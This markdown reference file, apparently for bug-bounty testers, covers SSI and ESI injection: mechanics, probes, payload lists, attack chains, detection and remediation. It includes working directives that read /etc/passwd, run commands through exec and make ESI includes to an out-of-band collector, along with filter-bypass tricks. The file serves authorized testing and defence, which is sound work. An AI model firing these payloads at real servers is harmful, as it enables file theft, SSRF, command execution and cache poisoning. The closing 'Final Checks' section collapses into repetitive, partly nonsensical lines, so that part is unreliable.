---
name: ssi-esi-injection
category: vulnerabilities
aliases: ["ssi", "esi", "server_side_include", "edge_side_include"]
description: Server-side includes and edge-side includes evaluated from user-controlled content
depends_on: []
---

# SSI and ESI Injection

Server-side includes (SSI) and edge-side includes (ESI) are template
directives evaluated by a web server, a reverse proxy, or a CDN. When user
content reaches an SSI/ESI-enabled response, the directive can read files,
execute commands, include remote content, or poison a cache. The parser is
small and the impact is often larger than the injection looks.

## When This Applies

Use this file when any of these are true:

- The server serves `.shtml`, `.shtm`, or `.stm` files, or has `SSI` enabled.
- A CDN or reverse proxy uses ESI (`Surrogate-Control`, `Edge-Control`).
- User content (profile, comment, filename, error page) is rendered into an
  SSI/ESI-enabled page.
- The response includes `<!--#include ... -->` or `<esi:include ...>`.
- A cache stores a response that contains user content.

## Mechanics and Parser Model

SSI directives are HTML comments:

```html
<!--#include virtual="/header.html" -->
<!--#include file="local.html" -->
<!--#exec cmd="id" -->
<!--#exec cgi="/cgi-bin/x" -->
<!--#set var="x" value="y" -->
<!--#echo var="DOCUMENT_ROOT" -->
```

ESI is XML-like:

```html
<esi:include src="http://example/header"/>
<esi:vars>$(HTTP_HOST)</esi:vars>
<esi:remove>...</esi:remove>
```

Parsers:

| Engine | Directive form | Capability |
| --- | --- | --- |
| Apache mod_include | `<!--#... -->` | include, exec, set, echo |
| nginx SSI | `<!--#... -->` | include, echo, set (no exec by default) |
| Varnish ESI | `<esi:include>` | remote include, variables |
| Akamai ESI | `<esi:include>` | remote include, variables |
| Fastly ESI | `<esi:include>` | remote include, variables |
| Squid ESI | `<esi:include>` | remote include |

`exec` is the code-execution directive; `include` is file read or SSRF;
`echo` leaks server variables. Apache's `exec` is often disabled, but
`include virtual` can still reach internal paths.

The cache layer matters. An ESI response may be cached by the edge; a
directive injected into a cached page can affect every user. That is a cache
poisoning chain, not just a reflected include.

SSI and ESI run at different stages:

1. The origin builds the page.
2. Apache or nginx evaluates SSI before sending.
3. A reverse proxy or CDN evaluates ESI at the edge.
4. The edge caches the assembled response.
5. The browser receives the result.

An SSI payload must reach the origin template. An ESI payload must reach a
response the edge treats as ESI-enabled. The headers `Surrogate-Control:
content="ESI/1.0"` and `Edge-Control` are the signal.

Cache key checks:

- Does the response vary on the header or field you control?
- Is the ESI response cached before or after assembly?
- Does the edge cache a 200 with a user-specific directive?
- Can you retrieve the cached object with a different cookie?

## Target Signals

- URLs ending in `.shtml` or responses with `X-Powered-By: SSI`.
- `<!--#` or `<esi:` in a response.
- `Surrogate-Control: content="ESI/1.0"` or `Edge-Control`.
- User content appears in a page served by a CDN.
- A profile or comment field is rendered without escaping and the page is
  cached.
- An error page includes the request path or a header.

## Probes

Use a control with the directive escaped or removed.

| Probe | Request shape | Control | What it proves |
| --- | --- | --- | --- |
| Include file | `<!--#include file="/etc/passwd" -->` | plain text | Local file read |
| Include virtual | `<!--#include virtual="/WEB-INF/web.xml" -->` | plain text | Internal path read |
| Exec | `<!--#exec cmd="id" -->` | plain text | Command execution |
| Echo | `<!--#echo var="DOCUMENT_ROOT" -->` | plain text | Server variables |
| ESI include | `<esi:include src="http://oob.example/"/>` | plain HTML | SSRF / remote include |
| ESI vars | `<esi:vars>$(HTTP_HOST)</esi:vars>` | plain | Header disclosure |
| Cache poison | inject into a cached page, then request as another user | private request | The directive is shared |
| Encoding bypass | `<!--#include%20file=...-->` | plain | Filter bypass |

Do not use `exec` on a production target unless the program explicitly allows
command validation. `include` and `echo` are safer first probes.

Test plan:

1. Confirm SSI/ESI is enabled with a benign `echo` or a literal directive.
2. Try `include` of a known public file; then a sensitive path.
3. Try `esi:include` to your collector; check the callback.
4. For cache poisoning, use a unique cache key and a second request.
5. Keep `exec` out unless it is explicitly authorized.
6. Record the parser and the exact directive.

## Payload Variants

```text
<!--#include virtual="/etc/passwd" -->
<!--#include file="/etc/passwd" -->
<!--#include virtual="/WEB-INF/web.xml" -->
<!--#exec cmd="id" -->
<!--#exec cgi="/cgi-bin/test" -->
<!--#echo var="DOCUMENT_ROOT" -->
<!--#set var="x" value="y" -->
<!--#printenv -->
<esi:include src="http://oob.example/"/>
<esi:include src="/internal/admin"/>
<esi:vars>$(HTTP_HOST)</esi:vars>
<esi:vars>$(QUERY_STRING)</esi:vars>
```

Encoding and parser variants:

- URL-encode spaces or `#`: `%23`, `%20`.
- Split the directive across lines.
- Use a different comment style accepted by the parser.
- Inject into a header that is reflected into an SSI page.
- Inject into a filename that is included by the page.

## Deployment Matrix

| Stack | Default | Practical difference |
| --- | --- | --- |
| Apache mod_include | Off until `Options +Includes` | `exec` needs `IncludesNOEXEC` off |
| nginx SSI | Off until `ssi on` | No `exec`; include and echo |
| Varnish | ESI enabled per response | Remote include, cache key matters |
| Akamai | ESI via `Edge-Control` | Edge cache and surrogate keys |
| Fastly | ESI via `Surrogate-Control` | VCL and cache rules |
| Squid | ESI enabled | Remote include, cache poisoning |

## Proof Minimum

A triager accepts this class only with:

1. The exact request and the injected field.
2. A control request with the directive escaped.
3. The rendered output: file content, variable value, remote include, or
   command output.
4. The parser: Apache, nginx, Varnish, or CDN, and the directive that worked.
5. For cache poisoning, the cached response and the second user who receives
   it.
6. For SSRF, the callback and the internal host reached.

A directive reflected as text is not evaluation. The output must show the
included content or the executed result.

## False-Positive Traps

- **The directive is escaped.** HTML encoding turns `<!--#` into text; the
  control shows the same literal.
- **SSI is off.** Apache without `Includes` serves the comment as text.
- **The page is not cached.** A reflected include is still file read, but not
  cache poisoning.
- **The CDN strips ESI.** The edge removes the tag before rendering.
- **The file is world-readable.** A public file is not a boundary bypass.
- **The command ran on your host.** A callback from your machine is not the
  target.

## Impact Ceiling

This class reaches:

- Local file read through `include file`.
- Internal path and SSRF through `include virtual` or `esi:include`.
- Command execution with Apache `exec` when enabled.
- Server variable disclosure through `echo`.
- Cache poisoning when the response is shared.

It does not reach the database by itself. A file read may expose credentials;
that is a chain with its own proof.

Severity depends on the directive and the cache. `include file` of a public
file is low; `include virtual` of an internal admin page is high; `exec` is
critical when enabled; a poisoned edge cache is high because every user is
affected.

## Chains

- **SSI include -> config read.** Read `.env` or `web.xml`, then use the
  credential within scope.
- **ESI include -> SSRF.** The edge fetches an internal URL; the callback is
  the proof.
- **SSI exec -> RCE.** Only when `exec` is enabled; prove the command and the
  user.
- **ESI cache poisoning -> stored XSS.** A cached directive renders for every
  user; the sink is the browser.
- **SSI echo -> path disclosure.** Server variables reveal the deploy layout
  for a later file read.

## Disclosed Anchors

- CWE-97: Improper Neutralization of Server-Side Includes.
- CWE-1336: Improper Neutralization of Special Elements Used in a Template
  Engine.
- OWASP WSTG-CONF-08: Testing for SSI Injection.
- Apache mod_include documentation: `exec` and `include` directives.

No public program report with a verifiable id was available when this file was
written. The probes and proof patterns are practitioner experience.

## Failure Modes

- **SSI disabled.** The directive is served as a comment.
- **`exec` disabled.** `include` still works; adjust the claim.
- **CDN strips the tag.** ESI is disabled for that response.
- **WAF.** The `<!--#` pattern is blocked; encoded forms may pass.
- **Cache miss.** A poison attempt on an uncached page does not persist.
- **File permissions.** The web user cannot read the target file.
- **Cache key includes the payload.** The poisoned response is not served to
  another user; the cache is not the chain.
- **HTML sanitizer.** The directive is escaped before the SSI parser; the
  control shows the literal.

## When Not to Use

- The server does not parse SSI or ESI.
- The user content is not rendered into an SSI/ESI-enabled page.
- The directive is HTML-escaped and the control confirms it.
- The program excludes command execution or cache poisoning.
- The only reachable page is a static file with no user content.
- The edge strips the ESI tag or the origin escapes the SSI directive.
- The cache is per-user and the directive is not shared.

## Detection Engineering

- A response with `<!--#` or `<esi:`.
- A `.shtml` request.
- `Surrogate-Control: ESI/1.0`.
- A file read or an SSRF from the web server.
- A cache entry with a user-controlled directive.
- An `exec` error in the server log.

## Remediation

- Disable SSI where it is not needed.
- Disable `exec` and restrict `include` paths.
- Escape user content before the SSI/ESI parser.
- Do not cache user-controlled ESI responses.
- Run the web server as a low-privilege user.
- Add a test with a literal directive.

## Tooling and Lab

```html
<!--#include virtual="/etc/passwd" -->
<!--#exec cmd="id" -->
<esi:include src="http://oob.example/"/>
```

Use a local Apache/nginx and a test page.

## Case Shapes

- **Apache.** SSI is on for `.shtml`; a profile field includes `/etc/passwd`.
- **nginx.** SSI is on; a comment includes an internal path.
- **Varnish.** ESI includes a remote URL; the edge fetches it.
- **Cache.** A cached page with a directive is served to every user.
- **CDN.** An ESI variable leaks the host header.

## Operator Checklist

1. Check for `.shtml` and `<!--#`.
2. Try a literal `echo` or `include`.
3. Try `esi:include` to a collector.
4. Check the cache behavior.
5. Record the directive and the parser.
6. Stop at one proof.

## Variant Notes

- **exec.** Apache only; often disabled.
- **include.** File read or SSRF.
- **ESI.** Remote include and variables.
- **Cache.** The poison is shared.
- **WAF.** The `<!--#` pattern may be blocked.

## Parser Path

- Apache mod_include evaluates `<!--#... -->`.
- nginx SSI evaluates `<!--#... -->` without exec.
- Varnish/Akamai/Fastly evaluate `<esi:...>`.
- The cache layer may store the result.
- The web user's permissions limit the read.

## Version Matrix

- Apache `Options +Includes`: SSI on.
- Apache `IncludesNOEXEC`: exec off.
- nginx `ssi on`: include/echo.
- Varnish ESI: per response.
- Akamai/Fastly: edge config.

## Evidence Details

- The request and the field.
- The directive and the parser.
- The file or the callback.
- The cache behavior.
- The web user.

## Field Notes

- `include` is file read or SSRF.
- `exec` is RCE.
- `echo` leaks variables.
- ESI is edge-side.
- A cache makes it shared.

## Limits

- One file read proves the parser.
- One callback proves the SSRF.
- One command proves RCE only if exec is on.

## Remediation Examples

```apache
# Disable exec
Options +IncludesNOEXEC
```

```nginx
# Disable SSI
ssi off;
```

## Lab Notes

Use a local Apache or nginx page. Send an `echo` and an `include`; check the
output.

## Final Checks

- The parser is identified.
- The directive is proven.
- The file read or callback is captured.
- The cache is checked.
- The web user is recorded.
- `exec` is not run without scope.
- The page is not production.

- A literal directive is the control.
- An `echo` proves the parser.
- An `include` proves the file read.
- An `esi:include` proves the SSRF.
- An `exec` proves RCE only if enabled.
- A cached page proves the shared impact.
- A low-privilege web user limits the read.

- A literal directive is the control.
- An `echo` proves the parser.
- An `include` proves the read.
- An `esi:include` proves the SSRF.
- An `exec` proves RCE only if enabled.
- A literal is the control.
- An echo is the parser.
- An include is the read.
- An esi:include is the SSRF.
- An exec is the RCE.
- A cache is the shared impact.
- A web user is the limit.
- A WAF is a bypass.
- A literal is the control.
- An echo is the parser.
- An include is the read.
- An exec is the RCE.
- A cache is the impact.
- A literal is the control.
- An exec is the RCE.
- A literal is the control.
- An exec is the RCE.
